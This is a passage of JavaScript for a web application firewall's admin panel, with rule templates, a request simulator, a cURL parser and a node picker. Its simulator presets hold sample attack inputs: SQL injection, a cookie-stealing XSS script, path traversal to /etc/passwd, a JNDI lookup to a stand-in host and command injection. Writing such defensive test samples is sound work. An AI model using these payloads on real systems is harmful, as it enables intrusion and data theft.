      [/^拦截 (\d+)$/, "Block $1"],
      [/^仅检测 (\d+)$/, "Observe $1"],
      [/^未挂载 (\d+)$/, "Unprotected $1"],
      [/^已停用 (\d+)$/, "Disabled $1"],
      [/^(\d+) 个站点尚未挂载防护$/, "$1 site(s) unprotected"],
      [/^(\d+) 个站点处于仅观察模式$/, "$1 site(s) in observe mode"],
      [/^(\d+) 个站点已停用$/, "$1 site(s) disabled"],
      [/^当前节点有 (\d+) 条活跃临时封禁$/, "$1 active temporary ban(s) on this node"],
      [/^(\d+) 条内置 · (\d+) 条自定义 · (\d+) 条例外 · (\d+) 条频控$/, "$1 managed · $2 custom · $3 exclusions · $4 rate rules"],
      [/^查看活跃封禁 \((\d+)\)$/, "Active Bans ($1)"],
      [/^自定义响应 (\d+)$/, "Custom $1"],
      [/^(.+) 已切为(拦截|仅检测)。$/, (w, n, m) => `${translatePart(n, w)} switched to ${m === "拦截" ? "Block" : "Observe"}.`],
      [/^(.+) 部分入口可能已更新，请检查当前状态。$/, (w, d) => `${translatePart(d, w)} Some entries may have been updated; please check current status.`],
      [/^(.+)请稍后重试；若持续失败，请联系管理员。$/, (w, d) => `${translatePart(d, w)} Please try again later.`],
      [/^(.+)请重新加载；若问题持续，请联系管理员。$/, (w, d) => `${translatePart(d, w)} Please reload the page.`],
    ],
  });
}

// ============================================================================
// Constants & Localization Helpers
// ============================================================================

const SEARCH_DEBOUNCE_MS = 180;
const HTTP_METHODS = ["GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"];

const CATEGORIES = [
  { key: "sqli", zh: "SQL 注入", en: "SQL Injection", icon: "db" },
  { key: "xss", zh: "跨站脚本 (XSS)", en: "XSS", icon: "code" },
  { key: "rce", zh: "命令与代码注入", en: "RCE / Command", icon: "terminal" },
  { key: "lfi", zh: "路径穿越与文件包含", en: "Path Traversal / LFI", icon: "folder" },
  { key: "ssrf", zh: "SSRF 服务端请求伪造", en: "SSRF", icon: "globe" },
  { key: "xxe", zh: "XXE 外部实体注入", en: "XXE", icon: "file" },
  { key: "ssti", zh: "模板注入 (SSTI)", en: "Template Injection", icon: "layers" },
  { key: "sensitive_file", zh: "敏感文件探测", en: "Sensitive Files", icon: "lock" },
  { key: "scanner_ua", zh: "扫描器与恶意爬虫", en: "Scanner / Bots", icon: "radar" },
  { key: "protocol_anomaly", zh: "HTTP 协议异常", en: "Protocol Anomaly", icon: "alert" },
];

const CATEGORY_MAP = Object.fromEntries(CATEGORIES.map((c) => [c.key, c]));

const CONDITION_FIELDS = [
  { value: "path", zh: "请求路径", en: "Path" },
  { value: "query", zh: "查询参数", en: "Query" },
  { value: "uri", zh: "完整 URI", en: "Full URI" },
  { value: "method", zh: "HTTP 方法", en: "Method" },
  { value: "host", zh: "主机名", en: "Host" },
  { value: "user_agent", zh: "User-Agent", en: "User-Agent" },
  { value: "cookie", zh: "Cookie", en: "Cookie" },
  { value: "header", zh: "指定请求头", en: "Header" },
  { value: "headers", zh: "全部请求头", en: "All Headers" },
  { value: "body", zh: "请求体", en: "Body" },
  { value: "client_ip", zh: "客户端 IP", en: "Client IP" },
];

const CONDITION_OPERATORS = [
  { value: "contains", zh: "包含", en: "contains" },
  { value: "equals", zh: "精确等于", en: "equals" },
  { value: "prefix", zh: "前缀", en: "starts with" },
  { value: "suffix", zh: "后缀", en: "ends with" },
  { value: "glob", zh: "通配符", en: "matches glob" },
  { value: "regex", zh: "安全正则", en: "matches regex" },
  { value: "cidr", zh: "CIDR 网段", en: "in CIDR" },
  { value: "gt", zh: "大于", en: ">" },
  { value: "lt", zh: "小于", en: "<" },
];

const RULE_TEMPLATES = {
  admin: {
    id: "protect-admin-path",
    name: "拦截外部访问管理后台",
    priority: 50,
    logic: "all",
    action: "deny",
    conditions: [
      { field: "path", operator: "prefix", value: "/admin", negate: false, raw: false },
      { field: "client_ip", operator: "cidr", value: "10.0.0.0/8", negate: true, raw: false },
    ],
  },
  ua: {
    id: "block-bad-scanner-ua",
    name: "屏蔽恶意扫描器 UA",
    priority: 60,
    logic: "any",
    action: "deny",
    conditions: [
      { field: "user_agent", operator: "contains", value: "sqlmap", negate: false, raw: false },
      { field: "user_agent", operator: "contains", value: "nikto", negate: false, raw: false },
    ],
  },
  ip: {
    id: "allow-internal-cidr",
    name: "内网来源跳过检查",
    priority: 20,
    logic: "all",
    action: "allow_skip",
    skip_groups: [],
    conditions: [
      { field: "client_ip", operator: "cidr", value: "192.168.0.0/16", negate: false, raw: false },
    ],
  },
  body: {
    id: "block-risky-post-body",
    name: "高危 POST 请求体拦截",
    priority: 80,
    logic: "all",
    action: "deny",
    conditions: [
      { field: "method", operator: "equals", value: "POST", negate: false, raw: false },
      { field: "body", operator: "regex", value: "(?i)eval\\s*\\(", negate: false, raw: false },
    ],
  },
  blank: {
    id: "",
    name: "",
    priority: 100,
    logic: "all",
    action: "deny",
    conditions: [{ field: "path", operator: "prefix", value: "/", negate: false, raw: false }],
  },
};

const SIM_PRESETS = {
  sqli: {
    method: "GET",
    host: "api.example.com",
    path: "/api/v1/users",
    query: "id=1%20UNION/**/SELECT%20username,password%20FROM%20users--",
    headers: "User-Agent: Mozilla/5.0\nAccept: application/json",
    body: "",
    source_ip: "203.0.113.10",
    body_truncated: false,
  },
  xss: {
    method: "POST",
    host: "blog.example.com",
    path: "/api/comments",
    query: "",
    headers: "Content-Type: application/json\nUser-Agent: Mozilla/5.0",
    body: '{"content":"<script>alert(document.cookie)</script>"}',
    source_ip: "203.0.113.11",
    body_truncated: false,
  },
  lfi: {
    method: "GET",
    host: "files.example.com",
    path: "/downloads/..%2f..%2fetc/passwd",
    query: "",
    headers: "User-Agent: curl/8.5.0",
    body: "",
    source_ip: "203.0.113.12",
    body_truncated: false,
  },
  rce: {
    method: "POST",
    host: "app.example.com",
    path: "/api/run",
    query: "",
    headers: "User-Agent: ${jndi:ldap://evil.example/a}\nContent-Type: text/plain",
    body: "cmd=; cat /etc/passwd",
    source_ip: "203.0.113.13",
    body_truncated: false,
  },
  benign: {
    method: "POST",
    host: "media.example.com",
    path: "/api/v1/items/search",
    query: "page=1&limit=20",
    headers: "Content-Type: application/json\nUser-Agent: Mozilla/5.0",
    body: '{"keyword":"interstellar","year":2014}',
    source_ip: "198.51.100.24",
    body_truncated: false,
  },
};

const activeLocale = () => {
  if (window.NREUI && window.NREUI.i18n && typeof window.NREUI.i18n.getLocale === "function") {
    return window.NREUI.i18n.getLocale();
  }
  const attr =
    document.documentElement?.getAttribute("data-locale") ||
    document.documentElement?.getAttribute("lang") ||
    "zh-CN";
  return String(attr).toLowerCase().startsWith("en") ? "en-US" : "zh-CN";
};

const isEn = () => activeLocale() === "en-US";
const pickL = (zh, en) => (isEn() ? en : zh);

const categoryLabel = (key) => {
  const item = CATEGORY_MAP[key];
  if (!item) return key || "-";
  return pickL(item.zh, item.en);
};

const profileLabel = (profile) =>
  ({
    relaxed: pickL("宽松", "Relaxed"),
    balanced: pickL("平衡", "Balanced"),
    strict: pickL("严格", "Strict"),
  })[profile] || profile || pickL("平衡", "Balanced");

const modeLabel = (mode) =>
  ({
    deny: pickL("拦截中", "Blocking"),
    observe: pickL("仅观察", "Observe Only"),
    off: pickL("已关闭", "Off"),
  })[mode] || pickL("仅观察", "Observe Only");

const actionLabel = (action) =>
  ({
    deny: pickL("拦截", "Block"),
    observe: pickL("仅观察", "Observe"),
    allow_skip: pickL("放行跳过", "Allow Skip"),
    score: pickL("累加异常分", "Add Score"),
  })[action] || action;

const fieldLabel = (field) => {
  const f = CONDITION_FIELDS.find((x) => x.value === field);
  return f ? pickL(f.zh, f.en) : field;
};

const opLabel = (op) => {
  const o = CONDITION_OPERATORS.find((x) => x.value === op);
  return o ? pickL(o.zh, o.en) : op;
};

const escapeText = (value) =>
  String(value == null ? "" : value)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");

const $ = (selector, root = document) => (root && root.querySelector ? root.querySelector(selector) : null);
const $$ = (selector, root = document) =>
  root && root.querySelectorAll ? Array.from(root.querySelectorAll(selector)) : [];

const debounce = (fn, ms = SEARCH_DEBOUNCE_MS) => {
  let timer = null;
  return (...args) => {
    if (timer) clearTimeout(timer);
    timer = setTimeout(() => {
      timer = null;
      fn(...args);
    }, ms);
  };
};

// ============================================================================
// Core Pure Helpers (Tested by agents.test.mjs)
// ============================================================================

let selectedAgentID = "";
let agentsCache = [];

const isSkipReason = (reason) => {
  const r = String(reason || "").trim();
  return Boolean(
    r &&
      r !== "rule_matched" &&
      r !== "rule_match" &&
      r !== "rate_limit_exceeded" &&
      r !== "active_ban",
  );
};

const eventMode = (event) => {
  if (!event) return "observe";
  if (event.disposition === "deny") return "deny";
  if (isSkipReason(event.reason)) return "skip";
  return "observe";
};

const isLegacyMissingRuleEvent = (event) =>
  Boolean(event && !String(event.rule_id || "").trim() && eventMode(event) !== "skip");

const reasonLabel = (reason, event = null) => {
  const r = String(reason || "").trim();
  const known = {
    rule_matched: pickL("命中检测规则", "Matched detection rule"),
    rule_match: pickL("命中检测规则", "Matched detection rule"),
    body_window_skipped: pickL("请求体未完整检查", "Request body not fully inspected"),
    trusted_source_unavailable: pickL("无法确认请求来源", "Unable to verify request source"),
    source_unauthenticated: pickL("无法确认请求来源", "Unable to verify request source"),
    event_details_unavailable: pickL("检查结果详情不可用", "Inspection details unavailable"),
    rate_limit_exceeded: pickL("触发频控限速", "Rate limit exceeded"),
    active_ban: pickL("触发临时封禁", "Active temporary ban"),
  };
  if (known[r]) return known[r];
  if (r) return r;
  if (isLegacyMissingRuleEvent(event)) {
    return pickL("检测原因未上报（旧版节点 Agent）", "Reason not reported (legacy node Agent)");
  }
  return pickL("未提供原因", "No reason provided");
};

const exclusionPathPrefill = (rawPath) => {
  const raw = String(rawPath || "").trim();
  if (!raw) return "";
  const noQuery = raw.split("?")[0].split("#")[0].trim();
  if (!noQuery || !noQuery.startsWith("/")) return "";
  return noQuery;
};

const eventDetailExclusionState = (event) => {
  const hasRuleID = Boolean(event && String(event.rule_id || "").trim());
  const cat = String((event && event.category) || "").trim();
  const hasGroup = Boolean(cat && cat !== "custom");
  const prefillPath = exclusionPathPrefill(event && event.path);
  return {
    canExcludeRule: hasRuleID,
    canExcludeGroup: hasGroup,
    canExcludePath: Boolean(prefillPath),
    prefillPath,
    legacyMissingRule: isLegacyMissingRuleEvent(event),
  };
};

// Pure helper: builds canonical streamlined EntryOverlay JSON ONLY.
const buildOverlayPayload = (raw) => {
  if (!raw || typeof raw !== "object") return {};
  const out = {};
  if (raw.mode === "observe" || raw.mode === "deny" || raw.mode === "off") {
    out.mode = raw.mode;
  }
  if (raw.profile === "relaxed" || raw.profile === "balanced" || raw.profile === "strict") {
    out.profile = raw.profile;
  }
  const threshold = Number(raw.anomaly_threshold) || 0;
  if (threshold > 0) out.anomaly_threshold = threshold;
  const bodyBytes = Number(raw.body_inspect_max_bytes) || 0;
  if (bodyBytes >= 4096 && bodyBytes <= 65536) out.body_inspect_max_bytes = bodyBytes;
  const trunc = String(raw.body_truncated_action || "").trim();
  if (trunc === "allow_silent" || trunc === "observe_skip" || trunc === "deny") {
    out.body_truncated_action = trunc;
  }
  if (Array.isArray(raw.disabled_groups) && raw.disabled_groups.length > 0) {
    const groups = Array.from(
      new Set(raw.disabled_groups.map((g) => String(g || "").trim()).filter((g) => Boolean(CATEGORY_MAP[g]))),
    );
    if (groups.length) out.disabled_groups = groups;
  }
  if (
    raw.block_response &&
    (Number(raw.block_response.status_code) > 0 || String(raw.block_response.message || "").trim())
  ) {
    const br = {};
    if (Number(raw.block_response.status_code) > 0) br.status_code = Number(raw.block_response.status_code);
    if (String(raw.block_response.message || "").trim()) br.message = String(raw.block_response.message).trim();
    out.block_response = br;
  }
  return out;
};

// Pure helper: parses a cURL command or raw HTTP request into Simulator form fields.
const parseCurlOrHttp = (input) => {
  const raw = String(input || "").trim();
  if (!raw) return null;

  // Raw HTTP request: "POST /path?a=1 HTTP/1.1\nHost: example.com\n\nbody"
  const httpMatch = raw.match(/^(GET|POST|PUT|PATCH|DELETE|HEAD|OPTIONS)\s+(\S+)(?:\s+HTTP\/[\d.]+)?/i);
  if (httpMatch && !raw.toLowerCase().startsWith("curl ")) {
    const method = httpMatch[1].toUpperCase();
    const target = httpMatch[2];
    const [headPart, ...bodyParts] = raw.split(/\r?\n\r?\n/);
    const lines = headPart.split(/\r?\n/).slice(1);
    let host = "";
    const headers = [];
    for (const line of lines) {
      const idx = line.indexOf(":");
      if (idx <= 0) continue;
      const k = line.slice(0, idx).trim();
      const v = line.slice(idx + 1).trim();
      if (k.toLowerCase() === "host") host = v;
      else headers.push(`${k}: ${v}`);
    }
    let path = target;
    let query = "";
    const qIdx = target.indexOf("?");
    if (qIdx >= 0) {
      path = target.slice(0, qIdx) || "/";
      query = target.slice(qIdx + 1);
    }
    return { method, host, path, query, headers: headers.join("\n"), body: bodyParts.join("\n\n") };
  }

  // cURL command tokenizer supporting single/double quotes and line continuations
  const normalized = raw.replace(/\\\r?\n/g, " ");
  const tokens = [];
  let cur = "";
  let quote = "";
  for (let i = 0; i < normalized.length; i += 1) {
    const ch = normalized[i];
    if (quote) {
      if (ch === "\\" && quote === '"' && i + 1 < normalized.length) {
        cur += normalized[++i];
      } else if (ch === quote) {
        quote = "";
      } else {
        cur += ch;
      }
    } else if (ch === "'" || ch === '"') {
      quote = ch;
    } else if (/\s/.test(ch)) {
      if (cur) {
        tokens.push(cur);
        cur = "";
      }
    } else {
      cur += ch;
    }
  }
  if (cur) tokens.push(cur);
  if (!tokens.length || tokens[0].toLowerCase() !== "curl") return null;

  let method = "";
  let urlStr = "";
  const headers = [];
  const dataParts = [];
  for (let i = 1; i < tokens.length; i += 1) {
    const t = tokens[i];
    if ((t === "-X" || t === "--request") && tokens[i + 1]) {
      method = tokens[++i].toUpperCase();
    } else if ((t === "-H" || t === "--header") && tokens[i + 1]) {
      headers.push(tokens[++i]);
    } else if ((t === "-A" || t === "--user-agent") && tokens[i + 1]) {
      headers.push(`User-Agent: ${tokens[++i]}`);
    } else if ((t === "-b" || t === "--cookie") && tokens[i + 1]) {
      headers.push(`Cookie: ${tokens[++i]}`);
    } else if ((t === "-d" || t === "--data" || t === "--data-raw" || t === "--data-binary" || t === "--data-urlencode") && tokens[i + 1]) {
      dataParts.push(tokens[++i]);
    } else if (t === "--url" && tokens[i + 1]) {
      urlStr = tokens[++i];
    } else if (!t.startsWith("-") && !urlStr) {
      urlStr = t;
    }
  }
  if (!urlStr) return null;
  if (!/^https?:\/\//i.test(urlStr)) urlStr = `https://${urlStr}`;
  let parsedUrl;
  try {
    parsedUrl = new URL(urlStr);
  } catch {
    return null;
  }
  const body = dataParts.join("&");
  if (!method) method = body ? "POST" : "GET";
  let host = parsedUrl.host;
  const filteredHeaders = [];
  for (const h of headers) {
    const idx = h.indexOf(":");
    if (idx > 0 && h.slice(0, idx).trim().toLowerCase() === "host") {
      host = h.slice(idx + 1).trim();
    } else {
      filteredHeaders.push(h);
    }
  }
  return {
    method,
    host,
    path: parsedUrl.pathname || "/",
    query: parsedUrl.search ? parsedUrl.search.slice(1) : "",
    headers: filteredHeaders.join("\n"),
    body,
  };
};

const formatEventTime = (value) => {
  if (!value) return pickL("未记录", "Not recorded");
  const parsed = new Date(value);
  if (Number.isNaN(parsed.getTime())) return String(value);
  const locale = activeLocale();
  try {
    return new Intl.DateTimeFormat(locale, {
      year: "numeric",
      month: "2-digit",
      day: "2-digit",
      hour: "2-digit",
      minute: "2-digit",
      second: "2-digit",
      hour12: false,
    }).format(parsed);
  } catch {
    return parsed.toLocaleString(locale);
  }
};

const formatRemainingTTL = (ttlMs) => {
  const sec = Math.max(0, Math.ceil((Number(ttlMs) || 0) / 1000));
  if (sec < 60) return pickL(`${sec} 秒`, `${sec}s`);
  const min = Math.floor(sec / 60);
  const rem = sec % 60;
  return pickL(`${min} 分 ${rem} 秒`, `${min}m ${rem}s`);
};

const isInformativeServerMessage = (message) => {
  const trimmed = String(message || "").trim();
  if (!trimmed || trimmed === "请求失败") return false;
  if (/^(Failed to fetch|NetworkError|Load failed|network error)$/i.test(trimmed)) return false;
  return true;
};

const failureCopy = (error) => {
  const status = Number(error && error.status) || 0;
  const message = String((error && error.message) || "").trim();
  if (error && error.denied) {
    return status === 401
      ? {
          kind: "denied",
          title: "登录状态已失效",
          desc: "当前登录状态已失效或尚未登录。请重新登录宿主，或刷新页面后重试。",
          label: "重新检查权限",
        }
      : {
          kind: "denied",
          title: "无权管理防护设置",
          desc: "当前账号没有该节点的防火墙管理权限。请确认节点归属，或联系管理员开通权限后重试。",
          label: "重新检查权限",
        };
  }
  if (
    (error && (error.network || error.name === "TypeError")) ||
    status === 0 ||
    /Failed to fetch|NetworkError|Load failed|network error/i.test(message)
  ) {
    return {
      kind: "unavailable",
      title: "网络连接失败",
      desc: "无法连接宿主或节点。请检查网络、宿主地址或代理后重试。",
      label: "重新加载",
    };
  }
  if (status >= 500) {
    return {
      kind: "unavailable",
      title: "服务暂时不可用",
      desc: isInformativeServerMessage(message)
        ? `${message}请稍后重试；若持续失败，请联系管理员。`
        : "宿主或防护服务暂时不可用。请稍后重试；若持续失败，请联系管理员。",
      label: "重新加载",
    };
  }
  return {
    kind: "unavailable",
    title: "暂时无法加载防护设置",
    desc: isInformativeServerMessage(message)
      ? `${message}请重新加载；若问题持续，请联系管理员。`
      : "页面没有拿到防护状态。请重新加载；若问题持续，请联系管理员。",
    label: "重新加载",
  };
};

// ============================================================================
// HTTP Helpers & Panel Agent Discovery
// ============================================================================

// Both panels share one deadline for headers and body. A canceled tab
// cannot commit a late response, even if its transport ignores the signal.
const wafRequestJSON = async (path, options = {}) => {
  const { signal: parent, timeoutMs, readOnly, ...init } = options;
  const read = readOnly || !init.method || init.method === "GET";
  const controller = new AbortController();
  const abort = () => controller.abort();
  if (parent?.aborted) throw new DOMException("Aborted", "AbortError");
  parent?.addEventListener("abort", abort, { once: true });
  const timer = setTimeout(abort, timeoutMs || (read ? 45000 : 90000));
  try {
    const response = await fetch(path, { credentials: "same-origin", ...init, signal: controller.signal });
    let data = {};
    if (response.status !== 204) {
      try {
        data = await response.json();
        if (!data || typeof data !== "object") throw new Error();
      } catch {
        if (response.ok) {
          const message = read ? pickL("响应不完整，请重试", "Incomplete response. Try again.")
            : pickL("响应不完整，请刷新核对保存结果", "Incomplete response. Refresh to check if changes were saved.");
          throw Object.assign(new Error(message), { status: 502, isUserMessage: true });
        }
        data = {};
      }
    }
    if (controller.signal.aborted) throw new DOMException("Aborted", "AbortError");
    if (!response.ok) {
      const message = data.error || data.message;
      throw Object.assign(new Error(message || pickL("请求失败", "Request failed")), {
        status: response.status,
        denied: response.status === 401 || response.status === 403,
        isUserMessage: Boolean(message) && response.status < 500,
      });
    }
    return data;
  } catch (err) {
    if (parent?.aborted) throw new DOMException("Aborted", "AbortError");
    if (controller.signal.aborted) {
      const message = read ? pickL("读取超时，请重试", "Request timed out. Try again.")
        : pickL("操作响应超时，请刷新核对结果", "Operation timed out. Refresh to check the outcome.");
      throw Object.assign(new Error(message), { status: 504, isUserMessage: true });
    }
    if (!err.status) err.network = true;
    throw err;
  } finally {
    clearTimeout(timer);
    parent?.removeEventListener("abort", abort);
  }
};

const panelJSON = (path) => wafRequestJSON(path, { headers: { Accept: "application/json" } });

const apiJSON = async (path, options = {}) => {
  const method = options.method || "GET";
  const privileged = method !== "GET" && path !== "api/simulate";
  const write = privileged && !options.body?.dry_run;
  if (privileged && appState.overview?.access?.can_write === false) {
    throw new Error(pickL("当前账号只有查看权限", "Read-only access"));
  }
  if (write && (appState.writePending || window.WAFIPPanel?.busy)) {
    throw new Error(pickL("正在保存，请稍候", "A change is being saved. Please wait."));
  }
  const headers = { Accept: "application/json", ...(options.headers || {}) };
  let body = options.body;
  if (body !== undefined && typeof body !== "string") {
    headers["Content-Type"] = "application/json";
    body = JSON.stringify(body);
  }
  const node = selectedAgentID;
  if (write) setWritePending(true);
  try {
    const saved = await wafRequestJSON(path, { method, headers, body, signal: options.signal, readOnly: !write });
    if (write && saved.ready !== true) {
      throw Object.assign(new Error(pickL("未确认保存结果，请刷新核对", "Refresh to check whether the change was saved.")), { status: 502 });
    }
    if (node === selectedAgentID && write) {
      const kind = path.split("/")[1]?.split("?")[0];
      cancelRead(kind === "adaptive-ban" ? "rate-rules" : kind);
      if (["entries", "settings", "presets"].includes(kind)) cancelRead("overview");
      if (kind === "entries") cancelRead("activity");
    }
    return saved;
  } catch (error) {
    if (write && error.network) {
      error.message = pickL("连接中断，请刷新核对保存结果", "Connection lost. Refresh to check whether the change was saved.");
    }
    throw error;
  } finally {
    // A switch also owns the verification read after an ambiguous reply.
    // Keep both editors locked until toggleStage has reconciled that read.
    if (write && !appState.switchPending) setWritePending(false);
  }
};

// ============================================================================
// Node Picker (Preserves Exact Deployment-Filtering Logic for agents.test.mjs)
// ============================================================================

const parseAgentTime = (value) => {
  if (value == null || value === "") return 0;
  if (typeof value === "number" && Number.isFinite(value)) return value < 1e12 ? value * 1000 : value;
  const parsed = Date.parse(value);
  return Number.isFinite(parsed) ? parsed : 0;
};

const timeAgo = (value) => {
  const ts = parseAgentTime(value);
  if (!ts) return "";
  const delta = Date.now() - ts;
  if (delta < 60 * 1000) return "刚刚";
  if (delta < 60 * 60 * 1000) return `${Math.floor(delta / 60000)} 分钟前`;
  if (delta < 24 * 60 * 60 * 1000) return `${Math.floor(delta / 3600000)} 小时前`;
  return `${Math.floor(delta / 86400000)} 天前`;
};

const getAgentStatus = (agent) => {
  if (!agent) return "offline";
  if (agent.status === "offline" || agent.online === false) return "offline";
  if (agent.status === "failed") return "failed";
  if (agent.status === "pending") return "pending";
  if (agent.online === true || agent.status === "online") return "online";
  return "offline";
};

const isAgentOnline = (agent) => getAgentStatus(agent) === "online";

const agentDisplayName = (agent) => {
  if (!agent) return "";
  return agent.name && agent.name !== agent.id ? agent.name : agent.name || agent.id || "";
};

const agentSearchText = (agent) =>
  [agent?.name, agent?.id, agent?.ddns_domain, agent?.last_seen_ip, agent?.agent_url]
    .filter(Boolean)
    .join(" ")
    .toLowerCase();

const agentLabel = (agent) => {
  const label =
    agent.name && agent.name !== agent.id ? `${agent.name} · ${agent.id}` : agent.name || agent.id;
  return isAgentOnline(agent) ? label : `${label}（离线）`;
};

const mountAgentSearchSelect = (root, hiddenInput, placeholder) => {
  const picker = {
    root,
    hiddenInput,
    placeholder,
    open: false,
    disabled: false,
    statusFilter: "",
    sortBy: "last_seen",
    search: "",
    selected: "",
    onChange: null,
    close() {},
    setValue() {},
    setDisabled() {},
    refresh() {},
  };
  if (!root || !hiddenInput) return picker;

  const trigger = document.createElement("button");
  trigger.type = "button";
  trigger.className = "agent-search-select__trigger";
  trigger.setAttribute("aria-haspopup", "listbox");
  trigger.setAttribute("aria-expanded", "false");
  const statusDot = document.createElement("span");
  statusDot.className = "agent-search-select__status";
  statusDot.hidden = true;
  const label = document.createElement("span");
  label.className = "agent-search-select__label";
  const chevron = document.createElement("span");
  chevron.className = "agent-search-select__chevron";
  chevron.innerHTML =
    '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" aria-hidden="true"><polyline points="6 9 12 15 18 9"/></svg>';
  trigger.append(statusDot, label, chevron);

  const dropdown = document.createElement("div");
  dropdown.className = "agent-search-select__dropdown";
  dropdown.hidden = true;
  dropdown.id = "agent-picker-dropdown";
  trigger.setAttribute("aria-controls", dropdown.id);
  trigger.setAttribute("aria-label", placeholder);

  const searchWrap = document.createElement("div");
  searchWrap.className = "agent-search-select__search";
  const searchInput = document.createElement("input");
  searchInput.type = "search";
  searchInput.className = "agent-search-select__search-input";
  searchInput.placeholder = "搜索节点...";
  searchInput.setAttribute("aria-label", "搜索节点");
  searchInput.autocomplete = "off";
  searchWrap.append(searchInput);

  const filters = document.createElement("div");
  filters.className = "agent-search-select__filters";
  const filterButtons = [
    { value: "", text: "全部" },
    { value: "online", text: "在线" },
    { value: "offline", text: "离线" },
  ].map((opt) => {
    const btn = document.createElement("button");
    btn.type = "button";
    btn.className = "agent-search-select__chip";
    btn.textContent = opt.text;
    btn.dataset.status = opt.value;
    btn.addEventListener("click", () => {
      picker.statusFilter = opt.value;
      renderList();
    });
    filters.append(btn);
    return btn;
  });

  const list = document.createElement("div");
  list.className = "agent-search-select__list";
  list.setAttribute("role", "listbox");
  list.setAttribute("aria-label", "节点");

  const sortBar = document.createElement("div");
  sortBar.className = "agent-search-select__sort";
  sortBar.append(document.createTextNode("排序:"));
  const sortButtons = [
    { value: "last_seen", text: "最近活跃" },
    { value: "name", text: "名称" },
  ].map((opt) => {
    const btn = document.createElement("button");
    btn.type = "button";
    btn.className = "agent-search-select__chip";
    btn.textContent = opt.text;
    btn.dataset.sort = opt.value;
    btn.addEventListener("click", () => {
      picker.sortBy = opt.value;
      renderList();
    });
    sortBar.append(btn);
    return btn;
  });

  dropdown.append(searchWrap, filters, list, sortBar);
  root.replaceChildren(trigger, dropdown);

  const currentAgent = () => agentsCache.find((a) => a && a.id === picker.selected) || null;

  const syncTrigger = () => {
    hiddenInput.value = picker.selected;
    const agent = currentAgent();
    if (agent) {
      label.textContent = agentDisplayName(agent);
      label.dataset.empty = "false";
      statusDot.hidden = false;
      statusDot.className = `agent-search-select__status agent-search-select__status--${getAgentStatus(agent)}`;
      trigger.title = agentLabel(agent);
    } else if (picker.selected) {
      label.textContent = picker.selected;
      label.dataset.empty = "false";
      statusDot.hidden = true;
      trigger.title = picker.selected;
    } else {
      label.textContent = placeholder;
      label.dataset.empty = "true";
      statusDot.hidden = true;
      trigger.title = placeholder;
    }
    trigger.setAttribute("aria-label", `节点：${label.textContent}`);
  };

  const filteredAgents = () => {
    const q = picker.search.trim().toLowerCase();
    let result = agentsCache.slice();
    if (picker.statusFilter) result = result.filter((a) => getAgentStatus(a) === picker.statusFilter);
    if (q) result = result.filter((a) => agentSearchText(a).includes(q));
    const locale = activeLocale();
    result.sort((a, b) =>
      picker.sortBy === "name"
        ? String(agentDisplayName(a)).localeCompare(String(agentDisplayName(b)), locale)
        : parseAgentTime(b.last_seen_at) - parseAgentTime(a.last_seen_at),
    );
    return result;
  };

  const emitChange = (value) => {
    picker.setValue(value);
    picker.close();
    trigger.focus();
    if (typeof picker.onChange === "function") picker.onChange(value);
  };

  const renderList = () => {
    filterButtons.forEach((b) =>
      b.setAttribute("aria-pressed", b.dataset.status === picker.statusFilter ? "true" : "false"),
    );
    sortButtons.forEach((b) =>
      b.setAttribute("aria-pressed", b.dataset.sort === picker.sortBy ? "true" : "false"),
    );
    const items = filteredAgents();
    list.replaceChildren();
    if (!picker.search.trim() && !picker.statusFilter && agentsCache.length) {
      const clear = document.createElement("button");
      clear.type = "button";
      clear.className = "agent-search-select__option";
      clear.setAttribute("role", "option");
      clear.setAttribute("aria-selected", picker.selected ? "false" : "true");
      const name = document.createElement("span");
      name.className = "agent-search-select__option-name";
      name.dataset.empty = "true";
      name.textContent = placeholder;
      clear.append(name);
      clear.addEventListener("click", () => emitChange(""));
      list.append(clear);
    }
    if (!items.length) {
      const empty = document.createElement("div");
      empty.className = "agent-search-select__empty";
      empty.textContent = agentsCache.length ? "没有匹配的节点" : "暂无已安装 Web 防火墙的节点";
      list.append(empty);
      return;
    }
    items.forEach((agent) => {
      const opt = document.createElement("button");
      opt.type = "button";
      opt.className = "agent-search-select__option";
      opt.dataset.node = agent.id;
      opt.setAttribute("role", "option");
      opt.setAttribute("aria-selected", agent.id === picker.selected ? "true" : "false");
      const dot = document.createElement("span");
      dot.className = `agent-search-select__status agent-search-select__status--${getAgentStatus(agent)}`;
      const name = document.createElement("span");
      name.className = "agent-search-select__option-name";
      name.textContent = agentDisplayName(agent);
      const meta = document.createElement("span");
      meta.className = "agent-search-select__option-meta";
      meta.textContent = timeAgo(agent.last_seen_at) || (isAgentOnline(agent) ? "在线" : "离线");
      opt.append(dot, name, meta);
      opt.addEventListener("click", () => emitChange(agent.id));
      list.append(opt);
    });
  };

  picker.close = () => {
    picker.open = false;
    picker.search = "";
    picker.statusFilter = "";
    picker.sortBy = "last_seen";
    searchInput.value = "";
    dropdown.hidden = true;
    trigger.setAttribute("aria-expanded", "false");
  };
  picker.setValue = (value) => {
    picker.selected = String(value || "");
    syncTrigger();
  };
  picker.setDisabled = (next) => {
    picker.disabled = Boolean(next);
    trigger.disabled = picker.disabled;
    searchInput.disabled = picker.disabled;
  };
  picker.refresh = (selected) => {
    if (selected !== undefined) picker.selected = String(selected || "");
    syncTrigger();
    if (picker.open) renderList();
  };

  trigger.addEventListener("click", () => {
    if (picker.disabled) return;
    if (picker.open) return picker.close();
    picker.open = true;
    dropdown.hidden = false;
    trigger.setAttribute("aria-expanded", "true");
    renderList();
    searchInput.focus();
  });
  searchInput.addEventListener("input", () => {
    picker.search = searchInput.value;
    renderList();
  });
  root.addEventListener("keydown", (event) => {
    if (event.key === "Escape" && picker.open) {
      event.preventDefault();
      picker.close();
      trigger.focus();
    } else if (
      picker.open &&
      event.key === "Enter" &&
      document.activeElement?.getAttribute("role") === "option"
    ) {
      event.preventDefault();
      document.activeElement.click();
    } else if (picker.open && (event.key === "ArrowDown" || event.key === "ArrowUp")) {
      const options = Array.from(list.querySelectorAll('[role="option"]'));
      if (!options.length) return;
      event.preventDefault();
      const idx = options.indexOf(document.activeElement);
      const next =
        idx < 0
          ? event.key === "ArrowDown"
            ? 0
            : options.length - 1
          : (idx + (event.key === "ArrowDown" ? 1 : -1) + options.length) % options.length;
      options[next].focus();
    }
  });
  root.addEventListener("focusout", (event) => {
